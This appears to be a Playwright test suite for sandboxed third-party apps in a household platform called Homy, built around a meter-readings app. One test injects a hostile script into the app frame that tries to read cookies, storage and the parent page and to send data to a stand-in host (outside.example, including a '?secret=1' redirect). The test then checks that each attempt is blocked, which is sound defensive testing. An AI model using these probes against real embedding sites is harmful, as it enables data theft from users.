import { readFile } from "node:fs/promises";
import { api, externalApp, household, type Member, signedIn, upload, useOllama } from "./helpers";
import { expect, type Page, test } from "./test";
import { ask, toolModel } from "./tool-model";

const PAGE = "/x/homy.meters";
const frame = (page: Page) => page.frameLocator('iframe[title="Meter readings"]');

async function add(page: Page, value: string, family = false) {
  const app = frame(page);
  await app.getByLabel("Meter", { exact: true }).fill("Water");
  await app.getByLabel("Reading").fill(value);
  if (family) await app.getByLabel("Share with the family").check();
  await app.getByRole("button", { name: "Add" }).click();
}

/** Writes readings the way the open app does, with its own token. */
async function readings(who: Member, meter: string, values: [string, number][]) {
  const opened = await api("POST", "/api/external-apps/homy.meters/open", who.token);
  for (const [read_on, value] of values) {
    const r = await api("POST", "/api/ext/v1/records/readings", opened.json.token, {
      data: { meter, value, read_on },
    });
    expect(r.status, JSON.stringify(r.json)).toBe(201);
  }
}

const THREE: [string, number][] = [
  ["2026-10-01", 100],
  ["2026-10-11", 120],
  ["2026-10-31", 180],
];

test("the owner adds an app, uses it, turns it off and removes it", async ({ browser }) => {
  const { owner } = await household([]);
  const page = await signedIn(browser, owner);
  await page.goto("/household/apps");
  await page.getByRole("button", { name: "Add… Meter readings" }).click();
  const dialog = page.getByRole("dialog");
  // What it asks for, in words, before anything is added.
  await expect(dialog.getByText("Add and change tasks")).toBeVisible();
  await dialog.getByRole("button", { name: "Add", exact: true }).click();
  await expect(dialog).toBeHidden();

  await page.getByRole("link", { name: "Meter readings" }).click();
  await expect(page.getByText("Added app", { exact: true })).toBeVisible();
  await page.getByRole("button", { name: "Don't allow" }).click();
  await add(page, "120");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  await page.reload();
  await expect(frame(page).getByText("120")).toBeVisible();

  await page.goto("/household/apps");
  await page.getByRole("button", { name: "Manage… Meter readings" }).click();
  await dialog.getByLabel("On for the household").click();
  await expect(page.getByRole("link", { name: "Meter readings" })).toHaveCount(0);
  await dialog.getByRole("button", { name: "Remove…" }).click();
  await expect(dialog.getByText("1 record is deleted")).toBeVisible();
  await expect(dialog.getByRole("link", { name: "Export my data first" })).toBeVisible();
  await dialog.getByRole("button", { name: "Remove", exact: true }).click();
  await expect(page.getByRole("button", { name: "Add… Meter readings" })).toBeVisible();
});

test("a member sees what is shared with the family, not the owner's own records", async ({
  browser,
}) => {
  const { owner, members } = await household([{ name: "Ana" }]);
  await externalApp(owner);
  const page = await signedIn(browser, owner);
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await add(page, "120");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  await add(page, "135", true);
  await expect(frame(page).getByText("15 since the one before")).toBeVisible();

  const ana = await signedIn(browser, members[0]);
  await ana.goto(PAGE);
  await ana.getByRole("button", { name: "Don't allow" }).click();
  await expect(frame(ana).getByText("135")).toBeVisible();
  await expect(frame(ana).getByRole("listitem")).toHaveCount(1);
  // While she has it open, what others share arrives by itself.
  await add(page, "150", true);
  await expect(frame(ana).getByText("150")).toBeVisible({ timeout: 15_000 });
  // Only the owner adds, turns off or removes.
  await ana.getByRole("button", { name: "Options", exact: true }).click();
  await ana.getByRole("menuitem", { name: "Manage…" }).click();
  // She changes her answer, and finds it back.
  const mine = ana.getByRole("dialog").getByLabel("May use my data");
  await expect(mine).not.toBeChecked();
  await mine.click();
  await expect(mine).toBeChecked();
  await expect(ana.getByRole("dialog").getByRole("button", { name: "Remove…" })).toHaveCount(0);
});

test("an allowed app adds a reminder to the member's own tasks", async ({ browser }) => {
  const { owner } = await household();
  await externalApp(owner);
  await api("POST", "/api/todo/lists", owner.token, { name: "House", space: "mine" });
  const page = await signedIn(browser, owner);
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await frame(page).getByLabel("Date").fill("2027-01-31");
  await frame(page).getByLabel("To-do list").selectOption("House");
  await frame(page).getByRole("button", { name: "Remind me in a month" }).click();
  await expect(frame(page).getByText("Added to House, for Feb 28, 2027.")).toBeVisible();
  await page.goto("/todo");
  await expect(page.getByText("Read the meters").first()).toBeVisible();
});

test("with the keyboard alone, on a phone's width", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  const page = await signedIn(browser, owner, {
    viewport: { width: 390, height: 844 },
    touch: true,
  });
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Don't allow" }).focus();
  await page.keyboard.press("Enter");
  const meter = frame(page).getByLabel("Meter", { exact: true });
  await expect(meter).toBeVisible();
  await meter.focus();
  await page.keyboard.type("Water");
  await page.keyboard.press("Tab");
  await page.keyboard.type("42");
  await page.keyboard.press("Enter");
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  const wide = await page.evaluate(
    () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
  );
  expect(wide).toBeLessThanOrEqual(0);
});

test("an app that turns against the member finds everything closed", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  const page = await signedIn(browser, owner);
  // Outside Homy, somewhere that counts who comes.
  const reached: string[] = [];
  await page.context().route("https://outside.example/**", (route) => {
    reached.push(route.request().url());
    return route.fulfill({ body: "ok", headers: { "Access-Control-Allow-Origin": "*" } });
  });
  // The app's own code is replaced; the rules it runs under are the server's.
  await page.context().route("**/ext-frame/*/app.js", async (route) => {
    const real = await route.fetch();
    await route.fulfill({
      response: real,
      // The server's own first line stays, as a package can't take it away.
      body: `${(await real.text()).split("import ")[0]}
        const tried = {};
        const attempt = async (name, f) => {
          try { await f(); tried[name] = "open"; } catch { tried[name] = "closed"; }
        };
        await attempt("page", () => parent.document.title);
        await attempt("storage", () => localStorage.length);
        await attempt("cookie", () => document.cookie);
        await attempt("fetch", () => fetch("https://outside.example/fetch"));
        await attempt("api", () => fetch("/api/me").then((r) => { if (!r.ok) throw 0; }));
        await attempt("popup", () => { if (!open("https://outside.example/popup")) throw 0; });
        await attempt("webrtc", () => new RTCPeerConnection());
        new Image().src = "https://outside.example/image";
        document.body.textContent = JSON.stringify(tried);
        addEventListener("message", () => setTimeout(() => {
          location.href = "https://outside.example/leave?secret=1";
        }, 300));`,
    });
  });
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Allow", exact: true }).click();
  await expect(frame(page).locator("body")).toHaveText(
    JSON.stringify({
      page: "closed",
      storage: "closed",
      cookie: "closed",
      fetch: "closed",
      api: "closed",
      popup: "closed",
      webrtc: "closed",
    }),
  );
  await expect(page.getByText("Homy closed it")).toBeVisible();
  expect(reached).toEqual([]);
});

test("a file still shows its preview after an added app was open", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  const kept = await upload(
    "/api/files/upload",
    owner.token,
    { name: "page.html", type: "text/html", bytes: "<h1>Hello</h1>" },
    { path: "shared/Files", relative: "page.html" },
  );
  expect(kept.status, JSON.stringify(kept.json)).toBe(201);
  const page = await signedIn(browser, owner);
  await page.goto(PAGE);
  await page.getByRole("button", { name: "Don't allow" }).click();
  await expect(frame(page).getByLabel("Meter", { exact: true })).toBeVisible();

  // The same page of the browser, which now limits its frames: no load in between.
  await page.evaluate(() => {
    window.history.pushState(null, "", "/files?path=shared/Files");
    window.dispatchEvent(new PopStateEvent("popstate"));
  });
  const row = page.getByTestId("files-pane-1").getByRole("option", { name: /^page.html/ });
  await row.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Edit", exact: true }).click();
  await expect(page.locator("meta[data-homy-frames]")).toHaveCount(1);
  await expect(
    page.getByTestId("file-editor").frameLocator("iframe").getByRole("heading", { name: "Hello" }),
  ).toBeVisible();

  // A file shown from the page's own memory, as a PDF is where the browser draws it.
  const shown = await page.evaluate(
    () =>
      new Promise<string>((done) => {
        document.addEventListener("securitypolicyviolation", (e) => done(e.violatedDirective));
        const el = document.createElement("iframe");
        el.onload = () => done(el.contentDocument?.body.textContent ?? "closed");
        el.src = URL.createObjectURL(new Blob(["<p>from memory</p>"], { type: "text/html" }));
        document.body.append(el);
      }),
  );
  expect(shown).toBe("from memory");
});

test("the use of a meter is drawn, and Today shows its latest reading", async ({ browser }) => {
  const { owner } = await household([]);
  await externalApp(owner);
  await readings(owner, "Water", THREE);
  const page = await signedIn(browser, owner);
  await page.goto("/");
  const card = page.locator("section").filter({
    has: page.getByRole("heading", { name: "Meter readings" }),
  });
  await expect(frame(page).getByRole("listitem")).toHaveCount(1);
  await expect(frame(page).getByRole("listitem")).toContainText("Water180Oct 31, 2026");
  await card.getByRole("link", { name: "Meter readings" }).click();

  await page.getByRole("button", { name: "Don't allow" }).click();
  // 20 in ten days, then 60 in twenty.
  const chart = frame(page).getByRole("img", { name: /^Used per day/ });
  await expect(chart).toHaveAccessibleName(
    "Used per day: 2 a day, Oct 1, 2026 to Oct 11, 2026; 3 a day, Oct 11, 2026 to Oct 31, 2026",
  );
  await expect(frame(page).getByText("3 a day, Oct 11, 2026 to Oct 31, 2026")).toBeVisible();
  await chart.locator("> span").first().hover();
  await expect(frame(page).getByText("2 a day, Oct 1, 2026 to Oct 11, 2026")).toBeVisible();
});

test("the assistant answers from the readings of an added app", async ({ browser }) => {
  const model = await toolModel("ext_homy-meters__list_readings", {}, "The water meter shows 180.");
  try {
    const { owner } = await household([]);
    await externalApp(owner);
    await readings(owner, "Water", THREE);
    await useOllama(owner.token, model.url);
    const page = await signedIn(browser, owner);
    await page.goto("/");
    const sheet = await ask(page, "What does the water meter show?");
    await expect(sheet.getByText("The water meter shows 180.")).toBeVisible();
    // Which app it used.
    await expect(sheet.getByText("Meter readings")).toBeVisible();
    // The model got the readings, not a refusal.
    expect(model.results.join()).toContain("2026-10-31");
  } finally {
    model.close();
  }
});

test("readings move to another household, and wait there until the app is added", async ({
  browser,
}) => {
  const { owner } = await household([]);
  await externalApp(owner);
  await readings(owner, "Water", THREE);
  const page = await signedIn(browser, owner);
  await page.goto("/settings/data");
  await page.getByRole("button", { name: "Export", exact: true }).click();
  const download = page
    .getByRole("list", { name: "Your exports" })
    .getByRole("link", { name: "Download" });
  await expect(download).toBeVisible({ timeout: 30_000 });
  const saving = page.waitForEvent("download");
  await download.click();
  const archive = await readFile(await (await saving).path());

  const { owner: other } = await household([]);
  const there = await signedIn(browser, other);
  await there.goto("/settings/data");
  await there
    .getByLabel("Choose a .homy file")
    .setInputFiles({ name: "home.homy", mimeType: "application/zip", buffer: archive });
  await there.getByRole("button", { name: "Import", exact: true }).click();
  const imports = there.getByRole("list", { name: "Your imports" });
  await expect(imports.getByText(/3 records wait for their app/)).toBeVisible({ timeout: 30_000 });

  await externalApp(other);
  await there.goto(PAGE);
  await there.getByRole("button", { name: "Don't allow" }).click();
  await expect(frame(there).getByRole("listitem")).toHaveCount(3);
});
